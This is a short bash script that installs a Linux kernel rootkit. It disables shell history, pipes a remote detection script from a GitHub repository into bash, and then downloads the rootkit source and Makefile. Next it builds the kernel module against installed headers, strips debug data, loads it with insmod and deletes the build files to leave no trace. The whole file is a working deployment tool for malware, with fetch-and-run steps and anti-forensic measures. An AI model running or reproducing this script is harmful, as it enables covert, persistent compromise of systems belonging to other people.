#!/bin/bash

unset HISTFILE; set +o history
OUTPUT=$(curl -s "https://raw.githubusercontent.com/hackerronin/linux-rootkit/refs/heads/main/detect.sh" | bash 2>&1)

if echo "$OUTPUT" | grep -q "VERDICT: SUITABLE - this system can build and load the rootkit"; then
    cd /tmp
    mkdir rootkit
    curl -s -o /tmp/rootkit/debian_rootkit.c "https://raw.githubusercontent.com/hackerronin/linux-rootkit/refs/heads/main/debian_rootkit.c"
    curl -s -o /tmp/rootkit/Makefile "https://raw.githubusercontent.com/hackerronin/linux-rootkit/refs/heads/main/Makefile"
    cd /tmp/rootkit
    echo -e "System Update"
    apt update
    echo -e "Kernel Header Build"
    apt install -y build-essential linux-headers-$(uname -r)
    echo -e "Build For Kernel"
    make
    strip --strip-debug -R .BTF debian_rootkit.ko
    echo -e "Loading Into kernel"
    insmod debian_rootkit.ko
    dmesg | tail -5
    rm -rf /tmp/rootkit
else
    echo "system not capable for rootkit :("
fi
